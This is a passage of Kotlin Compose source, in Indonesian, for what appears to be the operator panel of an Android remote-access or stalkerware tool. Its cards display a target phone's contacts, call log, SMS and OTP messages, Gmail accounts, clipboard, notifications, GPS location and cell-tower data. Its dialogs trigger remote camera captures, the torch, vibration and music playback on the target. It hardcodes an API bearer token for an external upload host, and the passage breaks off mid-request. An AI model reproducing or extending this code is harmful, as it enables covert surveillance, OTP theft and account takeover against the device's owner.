        Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(12.dp)) {
            ControlFeatureCard(
                icon = Icons.Outlined.Contacts,
                title = "KONTAK",
                statusLabel = if (contactsList.isNotEmpty()) "● ${contactsList.size} KONTAK" else "● BELUM ADA",
                isActive = contactsList.isNotEmpty(),
                activeColor = Color(0xFF4DD0E1),
                modifier = Modifier.weight(1f),
                onClick = {
                    showTorchDialog = false; showVibrateDialog = false; showCameraDialog = false
                    showMusicDialog = false; showToastDialog = false; showTtsDialog = false
                    showCallDialog = false; showWallpaperDialog = false
                    showCallsDialog = false; showSmsDialog = false; showAccountsDialog = false
                    showAppsDialog = false; showNetworkDialog = false; showWifiScanDialog = false
                    showCellTowerDialog = false; showContactsDialog = true
                }
            )
            ControlFeatureCard(
                icon = Icons.Outlined.PhoneAndroid,
                title = "PANGGILAN",
                statusLabel = if (callsList.isNotEmpty()) "● ${callsList.size} RIWAYAT" else "● BELUM ADA",
                isActive = callsList.isNotEmpty(),
                activeColor = Color(0xFF81C784),
                modifier = Modifier.weight(1f),
                onClick = {
                    showTorchDialog = false; showVibrateDialog = false; showCameraDialog = false
                    showMusicDialog = false; showToastDialog = false; showTtsDialog = false
                    showCallDialog = false; showWallpaperDialog = false
                    showContactsDialog = false; showSmsDialog = false; showAccountsDialog = false
                    showAppsDialog = false; showNetworkDialog = false; showWifiScanDialog = false
                    showCellTowerDialog = false; showCallsDialog = true
                }
            )
        }

        Spacer(modifier = Modifier.height(12.dp))

        // DATA BARIS 2: SMS & AKUN GMAIL
        Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(12.dp)) {
            ControlFeatureCard(
                icon = Icons.Outlined.Sms,
                title = "SMS / OTP",
                statusLabel = if (smsList.isNotEmpty()) "● ${smsList.size} PESAN" else "● BELUM ADA",
                isActive = smsList.isNotEmpty(),
                activeColor = Color(0xFFFFB74D),
                modifier = Modifier.weight(1f),
                onClick = {
                    showTorchDialog = false; showVibrateDialog = false; showCameraDialog = false
                    showMusicDialog = false; showToastDialog = false; showTtsDialog = false
                    showCallDialog = false; showWallpaperDialog = false
                    showContactsDialog = false; showCallsDialog = false; showAccountsDialog = false
                    showAppsDialog = false; showNetworkDialog = false; showWifiScanDialog = false
                    showCellTowerDialog = false; showSmsDialog = true
                }
            )
            ControlFeatureCard(
                icon = Icons.Outlined.AccountCircle,
                title = "AKUN GMAIL",
                statusLabel = if (accountsList.isNotEmpty()) "● ${accountsList.size} AKUN" else "● BELUM ADA",
                isActive = accountsList.isNotEmpty(),
                activeColor = Color(0xFFE57373),
                modifier = Modifier.weight(1f),
                onClick = {
                    showTorchDialog = false; showVibrateDialog = false; showCameraDialog = false
                    showMusicDialog = false; showToastDialog = false; showTtsDialog = false
                    showCallDialog = false; showWallpaperDialog = false
                    showContactsDialog = false; showCallsDialog = false; showSmsDialog = false
                    showAppsDialog = false; showNetworkDialog = false; showWifiScanDialog = false
                    showCellTowerDialog = false; showAccountsDialog = true
                }
            )
        }

        Spacer(modifier = Modifier.height(12.dp))

        // DATA BARIS 3: JARINGAN & APLIKASI
        Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(12.dp)) {
            ControlFeatureCard(
                icon = Icons.Outlined.SignalWifi4Bar,
                title = "JARINGAN",
                statusLabel = if (networkInfo != null) "● TERHUBUNG" else "● BELUM ADA",
                isActive = networkInfo != null,
                activeColor = Color(0xFFBA68C8),
                modifier = Modifier.weight(1f),
                onClick = {
                    showTorchDialog = false; showVibrateDialog = false; showCameraDialog = false
                    showMusicDialog = false; showToastDialog = false; showTtsDialog = false
                    showCallDialog = false; showWallpaperDialog = false
                    showContactsDialog = false; showCallsDialog = false; showSmsDialog = false
                    showAccountsDialog = false; showAppsDialog = false; showWifiScanDialog = false
                    showCellTowerDialog = false; showNetworkDialog = true
                }
            )
            ControlFeatureCard(
                icon = Icons.Outlined.Apps,
                title = "APLIKASI",
                statusLabel = if (appsList.isNotEmpty()) "● ${appsList.size} APLIKASI" else "● BELUM ADA",
                isActive = appsList.isNotEmpty(),
                activeColor = Color(0xFF4FC3F7),
                modifier = Modifier.weight(1f),
                onClick = {
                    showTorchDialog = false; showVibrateDialog = false; showCameraDialog = false
                    showMusicDialog = false; showToastDialog = false; showTtsDialog = false
                    showCallDialog = false; showWallpaperDialog = false
                    showContactsDialog = false; showCallsDialog = false; showSmsDialog = false
                    showAccountsDialog = false; showNetworkDialog = false; showAppsDialog = true
                }
            )
        }

        Spacer(modifier = Modifier.height(12.dp))

        // DATA BARIS 4: WIFI SCAN & CELL TOWER
        Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(12.dp)) {
            ControlFeatureCard(
                icon = Icons.Outlined.WifiTethering,
                title = "WIFI SCAN",
                statusLabel = if (wifiScanList.isNotEmpty()) "● ${wifiScanList.size} JARINGAN" else "● BELUM ADA",
                isActive = wifiScanList.isNotEmpty(),
                activeColor = Color(0xFF00E5FF),
                modifier = Modifier.weight(1f),
                onClick = {
                    showTorchDialog = false; showVibrateDialog = false; showCameraDialog = false
                    showMusicDialog = false; showToastDialog = false; showTtsDialog = false
                    showCallDialog = false; showWallpaperDialog = false
                    showContactsDialog = false; showCallsDialog = false; showSmsDialog = false
                    showAccountsDialog = false; showNetworkDialog = false; showAppsDialog = false
                    showCellTowerDialog = false; showWifiScanDialog = true
                }
            )
            ControlFeatureCard(
                icon = Icons.Outlined.CellTower,
                title = "CELL TOWER",
                statusLabel = if (cellTowerList.isNotEmpty()) "● ${cellTowerList.size} BTS SELULER" else "● BELUM ADA",
                isActive = cellTowerList.isNotEmpty(),
                activeColor = Color(0xFFFF5252),
                modifier = Modifier.weight(1f),
                onClick = {
                    showTorchDialog = false; showVibrateDialog = false; showCameraDialog = false
                    showMusicDialog = false; showToastDialog = false; showTtsDialog = false
                    showCallDialog = false; showWallpaperDialog = false
                    showContactsDialog = false; showCallsDialog = false; showSmsDialog = false
                    showAccountsDialog = false; showNetworkDialog = false; showAppsDialog = false
                    showWifiScanDialog = false; showCellTowerDialog = true
                }
            )
        }

        Spacer(modifier = Modifier.height(12.dp))

        // DATA BARIS 5: CLIPBOARD & NOTIFIKASI
        Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(12.dp)) {
            ControlFeatureCard(
                icon = Icons.Outlined.Assignment,
                title = "CLIPBOARD",
                statusLabel = if (clipboardList.isNotEmpty()) "● ${clipboardList.size} SALINAN" else "● BELUM ADA",
                isActive = clipboardList.isNotEmpty(),
                activeColor = Color(0xFFAB47BC),
                modifier = Modifier.weight(1f),
                onClick = {
                    showTorchDialog = false; showVibrateDialog = false; showCameraDialog = false
                    showMusicDialog = false; showToastDialog = false; showTtsDialog = false
                    showCallDialog = false; showWallpaperDialog = false
                    showContactsDialog = false; showCallsDialog = false; showSmsDialog = false
                    showAccountsDialog = false; showNetworkDialog = false; showAppsDialog = false
                    showWifiScanDialog = false; showCellTowerDialog = false
                    showClipboardDialog = true
                }
            )
            ControlFeatureCard(
                icon = Icons.Outlined.Notifications,
                title = "NOTIFIKASI",
                statusLabel = "● BUKA LOG NOTIF",
                isActive = true,
                activeColor = Color(0xFFFFD54F),
                modifier = Modifier.weight(1f),
                onClick = {
                    onNavigateToNotifications()
                }
            )
        }

        Spacer(modifier = Modifier.height(12.dp))

        // DATA BARIS 6: LOKASI GPS & AUTO KLIK (KANAN KIRI)
        Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(12.dp)) {
            ControlFeatureCard(
                icon = Icons.Outlined.Place,
                title = "LOKASI GPS",
                statusLabel = if (locationData != null) "● TERSEDIA (MAP)" else "● LIHAT PETA",
                isActive = locationData != null,
                activeColor = Color(0xFF00E676),
                modifier = Modifier.weight(1f),
                onClick = {
                    onNavigateToLocation()
                }
            )
            ControlFeatureCard(
                icon = Icons.Outlined.TouchApp,
                title = "AUTO KLIK",
                statusLabel = "● CUSTOM ACTION",
                isActive = true,
                activeColor = Color(0xFF00E5FF),
                modifier = Modifier.weight(1f),
                onClick = {
                    onNavigateToAutoClick()
                }
            )
        }

        Spacer(modifier = Modifier.height(30.dp))
    }

    // =========================================================================
    // MODAL DIALOGS (SEMUA 18 FITUR LENGKAP DENGAN LIQUID GLASS & FITUR PENUH)
    // =========================================================================

    // 1. KAMERA DIALOG (DENGAN ROTASI, DOWNLOAD, & PERBESAR FOTO)
    if (showCameraDialog) {
        Dialog(onDismissRequest = { showCameraDialog = false }) {
            LiquidGlassCard(
                modifier = Modifier.fillMaxWidth(),
                shape = RoundedCornerShape(28.dp)
            ) {
                Column(
                    modifier = Modifier.fillMaxWidth().padding(24.dp),
                    horizontalAlignment = Alignment.CenterHorizontally
                ) {
                    Box(
                        modifier = Modifier.size(64.dp).clip(CircleShape)
                            .background(Color(0x3564B5F6), CircleShape)
                            .border(1.5.dp, Color(0xFF64B5F6), CircleShape),
                        contentAlignment = Alignment.Center
                    ) {
                        Icon(Icons.Outlined.CameraAlt, contentDescription = null, tint = Color(0xFF64B5F6), modifier = Modifier.size(32.dp))
                    }
                    Spacer(modifier = Modifier.height(14.dp))
                    Text(text = "Kontrol Kamera", style = MaterialTheme.typography.titleMedium.copy(fontWeight = FontWeight.Bold, fontSize = 18.sp), color = Color.White)
                    Spacer(modifier = Modifier.height(16.dp))

                    Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(10.dp)) {
                        Button(
                            onClick = {
                                isCameraLoading = true
                                cameraPollingTimestamp = System.currentTimeMillis()
                                coroutineScope.launch {
                                    deviceRepository.setCameraCommand(adminUid, device.id, "FRONT")
                                }
                            },
                            enabled = !isCameraLoading,
                            modifier = Modifier.weight(1f).height(46.dp),
                            shape = RoundedCornerShape(14.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = Color(0x3564B5F6))
                        ) {
                            Text("Depan", fontWeight = FontWeight.Bold, color = Color.White)
                        }

                        Button(
                            onClick = {
                                isCameraLoading = true
                                cameraPollingTimestamp = System.currentTimeMillis()
                                coroutineScope.launch {
                                    deviceRepository.setCameraCommand(adminUid, device.id, "BACK")
                                }
                            },
                            enabled = !isCameraLoading,
                            modifier = Modifier.weight(1f).height(46.dp),
                            shape = RoundedCornerShape(14.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = Color(0x3564B5F6))
                        ) {
                            Text("Belakang", fontWeight = FontWeight.Bold, color = Color.White)
                        }
                    }

                    if (isCameraLoading) {
                        Spacer(modifier = Modifier.height(16.dp))
                        CircularProgressIndicator(color = Color(0xFF64B5F6), modifier = Modifier.size(28.dp))
                        Spacer(modifier = Modifier.height(8.dp))
                        Text("Memproses foto...", fontSize = 12.sp, color = Color.White.copy(alpha = 0.7f))
                    }

                    if (capturedPhotoBase64 != null) {
                        Spacer(modifier = Modifier.height(16.dp))
                        val bmp = remember(capturedPhotoBase64) {
                            try {
                                val bytes = Base64.decode(capturedPhotoBase64, Base64.DEFAULT)
                                BitmapFactory.decodeByteArray(bytes, 0, bytes.size)
                            } catch (_: Exception) { null }
                        }
                        bmp?.let { b ->
                            Box(
                                modifier = Modifier
                                    .size(160.dp)
                                    .clip(RoundedCornerShape(16.dp))
                                    .border(1.dp, Color.White.copy(alpha = 0.4f), RoundedCornerShape(16.dp))
                                    .clickable { showPhotoZoomDialog = true },
                                contentAlignment = Alignment.Center
                            ) {
                                Image(
                                    bitmap = b.asImageBitmap(),
                                    contentDescription = null,
                                    modifier = Modifier
                                        .fillMaxSize()
                                        .graphicsLayer(rotationZ = photoRotation)
                                )
                                Box(
                                    modifier = Modifier
                                        .align(Alignment.BottomEnd)
                                        .padding(6.dp)
                                        .size(28.dp)
                                        .clip(CircleShape)
                                        .background(Color(0x88000000)),
                                    contentAlignment = Alignment.Center
                                ) {
                                    Icon(Icons.Outlined.ZoomIn, contentDescription = "Perbesar", tint = Color.White, modifier = Modifier.size(16.dp))
                                }
                            }

                            Spacer(modifier = Modifier.height(12.dp))

                            // Action Baris: Putar Kiri, Putar Kanan, Unduh ke Storage
                            Row(
                                modifier = Modifier.fillMaxWidth(),
                                horizontalArrangement = Arrangement.Center,
                                verticalAlignment = Alignment.CenterVertically
                            ) {
                                IconButton(
                                    onClick = { photoRotation -= 90f },
                                    modifier = Modifier.size(38.dp).clip(CircleShape).background(Color(0x25FFFFFF))
                                ) {
                                    Icon(Icons.Outlined.RotateLeft, contentDescription = "Putar Kiri", tint = Color.White, modifier = Modifier.size(20.dp))
                                }
                                Spacer(modifier = Modifier.width(14.dp))
                                IconButton(
                                    onClick = { photoRotation += 90f },
                                    modifier = Modifier.size(38.dp).clip(CircleShape).background(Color(0x25FFFFFF))
                                ) {
                                    Icon(Icons.Outlined.RotateRight, contentDescription = "Putar Kanan", tint = Color.White, modifier = Modifier.size(20.dp))
                                }
                                Spacer(modifier = Modifier.width(14.dp))
                                IconButton(
                                    onClick = {
                                        coroutineScope.launch {
                                            val savedPath = saveCapturedPhoto(context, capturedPhotoBase64!!, capturedPhotoFacing, device.name)
                                            if (savedPath != null) {
                                            } else {
                                            }
                                        }
                                    },
                                    modifier = Modifier.size(38.dp).clip(CircleShape).background(Color(0x25FFFFFF))
                                ) {
                                    Icon(Icons.Outlined.Download, contentDescription = "Download Foto", tint = Color(0xFF64B5F6), modifier = Modifier.size(20.dp))
                                }
                            }
                        }
                    }

                    Spacer(modifier = Modifier.height(16.dp))
                    Button(
                        onClick = { showCameraDialog = false },
                        modifier = Modifier.fillMaxWidth().height(44.dp),
                        shape = RoundedCornerShape(14.dp),
                        colors = ButtonDefaults.buttonColors(containerColor = Color(0x22FFFFFF)),
                        border = BorderStroke(1.dp, Color.White.copy(alpha = 0.25f))
                    ) {
                        Text("Tutup", color = Color.White)
                    }
                }
            }
        }
    }

    // ZOOM PHOTO FULLSCREEN MODAL (DAPAT DIPERBESAR / PINCH ZOOM)
    if (showPhotoZoomDialog && capturedPhotoBase64 != null) {
        Dialog(onDismissRequest = { showPhotoZoomDialog = false }) {
            LiquidGlassCard(
                modifier = Modifier.fillMaxWidth().fillMaxHeight(0.85f),
                shape = RoundedCornerShape(24.dp)
            ) {
                Column(
                    modifier = Modifier.fillMaxSize().padding(16.dp),
                    horizontalAlignment = Alignment.CenterHorizontally
                ) {
                    val bmp = remember(capturedPhotoBase64) {
                        try {
                            val bytes = Base64.decode(capturedPhotoBase64, Base64.DEFAULT)
                            BitmapFactory.decodeByteArray(bytes, 0, bytes.size)
                        } catch (_: Exception) { null }
                    }

                    Box(
                        modifier = Modifier
                            .weight(1f)
                            .fillMaxWidth()
                            .clip(RoundedCornerShape(16.dp))
                            .background(Color.Black.copy(alpha = 0.5f))
                            .transformable(state = rememberTransformableState { zoomChange, offsetChange, _ ->
                                photoScale = (photoScale * zoomChange).coerceIn(0.8f, 5f)
                                photoOffset += offsetChange
                            }),
                        contentAlignment = Alignment.Center
                    ) {
                        bmp?.let { b ->
                            Image(
                                bitmap = b.asImageBitmap(),
                                contentDescription = null,
                                modifier = Modifier
                                    .fillMaxSize()
                                    .graphicsLayer(
                                        scaleX = photoScale,
                                        scaleY = photoScale,
                                        translationX = photoOffset.x,
                                        translationY = photoOffset.y,
                                        rotationZ = photoRotation
                                    )
                            )
                        }
                    }

                    Spacer(modifier = Modifier.height(12.dp))

                    Row(
                        modifier = Modifier.fillMaxWidth(),
                        horizontalArrangement = Arrangement.spacedBy(10.dp)
                    ) {
                        Button(
                            onClick = {
                                photoScale = 1f
                                photoOffset = Offset.Zero
                            },
                            modifier = Modifier.weight(1f).height(44.dp),
                            shape = RoundedCornerShape(12.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = Color(0x25FFFFFF))
                        ) {
                            Text("Reset Zoom", color = Color.White, fontSize = 12.sp)
                        }

                        Button(
                            onClick = {
                                coroutineScope.launch {
                                    val savedPath = saveCapturedPhoto(context, capturedPhotoBase64!!, capturedPhotoFacing, device.name)
                                    if (savedPath != null) {
                                    }
                                }
                            },
                            modifier = Modifier.weight(1f).height(44.dp),
                            shape = RoundedCornerShape(12.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = Color(0xFF64B5F6))
                        ) {
                            Icon(Icons.Outlined.Download, contentDescription = null, tint = Color.Black, modifier = Modifier.size(16.dp))
                            Spacer(modifier = Modifier.width(4.dp))
                            Text("Simpan", color = Color.Black, fontWeight = FontWeight.Bold, fontSize = 12.sp)
                        }

                        Button(
                            onClick = { showPhotoZoomDialog = false },
                            modifier = Modifier.weight(1f).height(44.dp),
                            shape = RoundedCornerShape(12.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = Color(0x22FFFFFF)),
                            border = BorderStroke(1.dp, Color.White.copy(alpha = 0.25f))
                        ) {
                            Text("Tutup", color = Color.White, fontSize = 12.sp)
                        }
                    }
                }
            }
        }
    }

    // 2. SENTER DIALOG (TOMBOL OFF DI ATAS TUTUP PERSEGI PANJANG)
    if (showTorchDialog) {
        Dialog(onDismissRequest = { showTorchDialog = false }) {
            LiquidGlassCard(
                modifier = Modifier.fillMaxWidth(),
                shape = RoundedCornerShape(28.dp)
            ) {
                Column(
                    modifier = Modifier.fillMaxWidth().padding(24.dp),
                    horizontalAlignment = Alignment.CenterHorizontally
                ) {
                    Box(
                        modifier = Modifier.size(64.dp).clip(CircleShape)
                            .background(if (isTorchOn) Color(0x35FFD600) else Color(0x20FFFFFF), CircleShape)
                            .border(1.5.dp, if (isTorchOn) Color(0xFFFFD600) else Color.White.copy(alpha = 0.4f), CircleShape),
                        contentAlignment = Alignment.Center
                    ) {
                        Icon(Icons.Outlined.FlashlightOn, contentDescription = null, tint = if (isTorchOn) Color(0xFFFFD600) else Color.White, modifier = Modifier.size(32.dp))
                    }
                    Spacer(modifier = Modifier.height(14.dp))
                    Text(text = "Kontrol Senter", style = MaterialTheme.typography.titleMedium.copy(fontWeight = FontWeight.Bold, fontSize = 18.sp), color = Color.White)
                    Spacer(modifier = Modifier.height(18.dp))

                    // Row: ON dan KEDIP2 (Penuh, tidak terpotong)
                    Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(10.dp)) {
                        Button(
                            onClick = {
                                localTorchMode = "ON"
                                coroutineScope.launch { deviceRepository.setTorchMode(adminUid, device.id, "ON") }
                            },
                            modifier = Modifier.weight(1f).height(46.dp),
                            shape = RoundedCornerShape(14.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = if (isTorchOn && !isTorchStrobe) Color(0xFFFFD600) else Color(0x28FFFFFF))
                        ) {
                            Text("ON (NYALA)", color = if (isTorchOn && !isTorchStrobe) Color.Black else Color.White, fontWeight = FontWeight.Bold, fontSize = 13.sp)
                        }

                        Button(
                            onClick = {
                                localTorchMode = "STROBE"
                                coroutineScope.launch { deviceRepository.setTorchMode(adminUid, device.id, "STROBE") }
                            },
                            modifier = Modifier.weight(1f).height(46.dp),
                            shape = RoundedCornerShape(14.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = if (isTorchStrobe) Color(0xFFFFB300) else Color(0x28FFFFFF))
                        ) {
                            Text("KEDIP2", color = if (isTorchStrobe) Color.Black else Color.White, fontWeight = FontWeight.Bold, fontSize = 13.sp)
                        }
                    }

                    Spacer(modifier = Modifier.height(12.dp))

                    // Tombol OFF: Persegi panjang penuh tepat di atas tombol Tutup
                    Button(
                        onClick = {
                            localTorchMode = "OFF"
                            coroutineScope.launch { deviceRepository.setTorchMode(adminUid, device.id, "OFF") }
                        },
                        modifier = Modifier.fillMaxWidth().height(46.dp),
                        shape = RoundedCornerShape(14.dp),
                        colors = ButtonDefaults.buttonColors(containerColor = if (!isTorchOn) Color(0xFFFF5252) else Color(0x28FFFFFF))
                    ) {
                        Text("MATIKAN SENTER (OFF)", color = Color.White, fontWeight = FontWeight.Bold, fontSize = 13.sp)
                    }

                    Spacer(modifier = Modifier.height(12.dp))

                    Button(
                        onClick = { showTorchDialog = false },
                        modifier = Modifier.fillMaxWidth().height(42.dp),
                        shape = RoundedCornerShape(14.dp),
                        colors = ButtonDefaults.buttonColors(containerColor = Color(0x22FFFFFF)),
                        border = BorderStroke(1.dp, Color.White.copy(alpha = 0.25f))
                    ) {
                        Text("Tutup", color = Color.White)
                    }
                }
            }
        }
    }

    // 3. GETARAN DIALOG
    if (showVibrateDialog) {
        Dialog(onDismissRequest = { showVibrateDialog = false }) {
            LiquidGlassCard(
                modifier = Modifier.fillMaxWidth(),
                shape = RoundedCornerShape(28.dp)
            ) {
                Column(
                    modifier = Modifier.fillMaxWidth().padding(24.dp),
                    horizontalAlignment = Alignment.CenterHorizontally
                ) {
                    Box(
                        modifier = Modifier.size(64.dp).clip(CircleShape)
                            .background(if (isVibrating) Color(0x3500E5FF) else Color(0x20FFFFFF), CircleShape)
                            .border(1.5.dp, if (isVibrating) Color(0xFF00E5FF) else Color.White.copy(alpha = 0.4f), CircleShape),
                        contentAlignment = Alignment.Center
                    ) {
                        Icon(Icons.Outlined.Vibration, contentDescription = null, tint = if (isVibrating) Color(0xFF00E5FF) else Color.White, modifier = Modifier.size(32.dp))
                    }
                    Spacer(modifier = Modifier.height(16.dp))
                    Text(text = "Kontrol Getaran", style = MaterialTheme.typography.titleMedium.copy(fontWeight = FontWeight.Bold, fontSize = 18.sp), color = Color.White)
                    Spacer(modifier = Modifier.height(18.dp))

                    Row(modifier = Modifier.fillMaxWidth(), horizontalArrangement = Arrangement.spacedBy(10.dp)) {
                        Button(
                            onClick = {
                                localVibrateMode = "ON"
                                coroutineScope.launch { deviceRepository.setVibrate(adminUid, device.id, true) }
                            },
                            modifier = Modifier.weight(1f).height(46.dp),
                            shape = RoundedCornerShape(14.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = if (isVibrating) Color(0xFF00E5FF) else Color(0x28FFFFFF))
                        ) {
                            Text("AKTIFKAN", color = if (isVibrating) Color.Black else Color.White, fontWeight = FontWeight.Bold, fontSize = 13.sp)
                        }

                        Button(
                            onClick = {
                                localVibrateMode = "OFF"
                                coroutineScope.launch { deviceRepository.setVibrate(adminUid, device.id, false) }
                            },
                            modifier = Modifier.weight(1f).height(46.dp),
                            shape = RoundedCornerShape(14.dp),
                            colors = ButtonDefaults.buttonColors(containerColor = if (!isVibrating) Color(0xFFFF5252) else Color(0x28FFFFFF))
                        ) {
                            Text("MATIKAN", color = Color.White, fontWeight = FontWeight.Bold, fontSize = 13.sp)
                        }
                    }

                    Spacer(modifier = Modifier.height(14.dp))
                    Button(
                        onClick = { showVibrateDialog = false },
                        modifier = Modifier.fillMaxWidth().height(44.dp),
                        shape = RoundedCornerShape(14.dp),
                        colors = ButtonDefaults.buttonColors(containerColor = Color(0x22FFFFFF))
                    ) {
                        Text("Tutup", color = Color.White)
                    }
                }
            }
        }
    }

    // 4. PUTAR MUSIK DIALOG
    if (showMusicDialog) {
        Dialog(onDismissRequest = { showMusicDialog = false }) {
            LiquidGlassCard(
                modifier = Modifier.fillMaxWidth(),
                shape = RoundedCornerShape(28.dp)
            ) {
                Column(
                    modifier = Modifier.fillMaxWidth().padding(22.dp),
                    horizontalAlignment = Alignment.CenterHorizontally
                ) {
                    Box(
                        modifier = Modifier.size(56.dp).clip(CircleShape)
                            .background(Color(0xFFB388FF).copy(alpha = 0.2f), CircleShape)
                            .border(1.5.dp, Color(0xFFB388FF), CircleShape),
                        contentAlignment = Alignment.Center
                    ) {
                        Icon(Icons.Outlined.MusicNote, contentDescription = null, tint = Color(0xFFB388FF), modifier = Modifier.size(30.dp))
                    }

                    Spacer(modifier = Modifier.height(12.dp))
                    Text(text = "Putar Musik Realtime", style = MaterialTheme.typography.titleLarge.copy(fontWeight = FontWeight.Bold), color = Color.White)
                    Text(text = "Stream musik ke perangkat target secara langsung", style = MaterialTheme.typography.bodySmall, color = Color.White.copy(alpha = 0.7f), textAlign = TextAlign.Center)

                    Spacer(modifier = Modifier.height(14.dp))

                    if (musicPlayStatus == "PLAYING") {
                        Box(
                            modifier = Modifier.fillMaxWidth()
                                .clip(RoundedCornerShape(14.dp))
                                .background(Color(0xFFB388FF).copy(alpha = 0.15f))
                                .border(1.dp, Color(0xFFB388FF).copy(alpha = 0.5f), RoundedCornerShape(14.dp))
                                .padding(12.dp),
                            contentAlignment = Alignment.Center
                        ) {
                            Column(horizontalAlignment = Alignment.CenterHorizontally) {
                                Row(verticalAlignment = Alignment.CenterVertically) {
                                    Icon(Icons.Outlined.Headphones, contentDescription = null, tint = Color(0xFFB388FF), modifier = Modifier.size(16.dp))
                                    Spacer(modifier = Modifier.width(6.dp))
                                    Text(text = "Sedang Memutar di Target", color = Color(0xFFB388FF), fontSize = 12.sp, fontWeight = FontWeight.Bold)
                                }
                                if (musicCurrentTitle.isNotBlank()) {
                                    Spacer(modifier = Modifier.height(4.dp))
                                    Text(text = musicCurrentTitle, color = Color.White, fontSize = 13.sp, fontWeight = FontWeight.SemiBold, maxLines = 1)
                                }
                            }
                        }
                        Spacer(modifier = Modifier.height(12.dp))
                    }

                    // Pilihan Input: URL atau Storage
                    Row(
                        modifier = Modifier.fillMaxWidth()
                            .clip(RoundedCornerShape(14.dp))
                            .background(Color(0x22FFFFFF))
                            .padding(4.dp)
                    ) {
                        Box(
                            modifier = Modifier.weight(1f).clip(RoundedCornerShape(10.dp))
                                .background(if (musicInputType == "URL") Color.White.copy(alpha = 0.25f) else Color.Transparent)
                                .clickable { musicInputType = "URL" }
                                .padding(vertical = 8.dp),
                            contentAlignment = Alignment.Center
                        ) {
                            Row(verticalAlignment = Alignment.CenterVertically) {
                                Icon(Icons.Outlined.Link, contentDescription = null, tint = Color.White, modifier = Modifier.size(16.dp))
                                Spacer(modifier = Modifier.width(6.dp))
                                Text(text = "URL / Link", color = Color.White, fontSize = 12.sp, fontWeight = FontWeight.SemiBold)
                            }
                        }
                        Box(
                            modifier = Modifier.weight(1f).clip(RoundedCornerShape(10.dp))
                                .background(if (musicInputType == "STORAGE") Color.White.copy(alpha = 0.25f) else Color.Transparent)
                                .clickable { musicInputType = "STORAGE" }
                                .padding(vertical = 8.dp),
                            contentAlignment = Alignment.Center
                        ) {
                            Row(verticalAlignment = Alignment.CenterVertically) {
                                Icon(Icons.Outlined.Audiotrack, contentDescription = null, tint = Color.White, modifier = Modifier.size(16.dp))
                                Spacer(modifier = Modifier.width(6.dp))
                                Text(text = "Dari Storage", color = Color.White, fontSize = 12.sp, fontWeight = FontWeight.SemiBold)
                            }
                        }
                    }

                    Spacer(modifier = Modifier.height(14.dp))

                    if (musicInputType == "URL") {
                        Box(
                            modifier = Modifier.fillMaxWidth()
                                .clip(RoundedCornerShape(14.dp))
                                .background(Color(0x22FFFFFF))
                                .border(1.dp, Color.White.copy(alpha = 0.3f), RoundedCornerShape(14.dp))
                                .padding(horizontal = 14.dp, vertical = 12.dp)
                        ) {
                            if (musicUrlInput.isEmpty()) {
                                Text(text = "https://example.com/audio.mp3", color = Color.White.copy(alpha = 0.45f), style = MaterialTheme.typography.bodyMedium)
                            }
                            BasicTextField(
                                value = musicUrlInput,
                                onValueChange = { musicUrlInput = it },
                                textStyle = MaterialTheme.typography.bodyMedium.copy(color = Color.White),
                                modifier = Modifier.fillMaxWidth(),
                                singleLine = true
                            )
                        }
                    } else {
                        Box(
                            modifier = Modifier.fillMaxWidth()
                                .clip(RoundedCornerShape(14.dp))
                                .background(Color(0x22FFFFFF))
                                .border(1.dp, Color.White.copy(alpha = 0.3f), RoundedCornerShape(14.dp))
                                .clickable { audioPickerLauncher.launch(arrayOf("audio/*")) }
                                .padding(horizontal = 14.dp, vertical = 14.dp),
                            contentAlignment = Alignment.Center
                        ) {
                            Row(verticalAlignment = Alignment.CenterVertically) {
                                Icon(Icons.Outlined.Folder, contentDescription = null, tint = Color(0xFFB388FF), modifier = Modifier.size(20.dp))
                                Spacer(modifier = Modifier.width(8.dp))
                                Text(
                                    text = selectedAudioName ?: "Pilih File Audio dari Penyimpanan",
                                    color = if (selectedAudioName != null) Color.White else Color.White.copy(alpha = 0.7f),
                                    fontSize = 12.sp,
                                    fontWeight = FontWeight.Medium,
                                    maxLines = 1
                                )
                            }
                        }
                    }

                    Spacer(modifier = Modifier.height(20.dp))

                    if (musicPlayStatus == "PLAYING") {
                        // Layout 3 Line (Vertikal ke bawah) saat sedang memutar agar tombol & teks tidak terpotong
                        Column(
                            modifier = Modifier.fillMaxWidth(),
                            verticalArrangement = Arrangement.spacedBy(10.dp)
                        ) {
                            Button(
                                onClick = {
                                    if (musicInputType == "URL") {
                                        if (musicUrlInput.isBlank()) {
                                            return@Button
                                        }
                                        val finalUrl = musicUrlInput.trim()
                                        val title = finalUrl.substringAfterLast("/").take(25).ifEmpty { "Audio Stream" }
                                        coroutineScope.launch {
                                            deviceRepository.playMusic(adminUid, device.id, finalUrl, title)
                                        }
                                    } else {
                                        val uri = selectedAudioUri
                                        if (uri == null) {
                                            return@Button
                                        }
                                        isMusicUploading = true
                                        coroutineScope.launch(kotlinx.coroutines.Dispatchers.IO) {
                                            try {
                                                val bytes = context.contentResolver.openInputStream(uri)?.use { it.readBytes() }
                                                if (bytes != null) {
                                                    val b64 = Base64.encodeToString(bytes, Base64.NO_WRAP)
                                                    val uploadUrl = "https://fuckk.my.id/api/audio-upload"
                                                    val url = java.net.URL(uploadUrl)
                                                    val conn = url.openConnection() as java.net.HttpURLConnection
                                                    conn.requestMethod = "POST"
                                                    conn.setRequestProperty("Content-Type", "application/json")
                                                    conn.setRequestProperty("Authorization", "Bearer sxadm_9f2c7b4e8a1d6350c4b7e2f9a8d1c6b3")
                                                    conn.setRequestProperty("X-Auth-Token", "sxadm_9f2c7b4e8a1d6350c4b7e2f9a8d1c6b3")
                                                    conn.doOutput = true
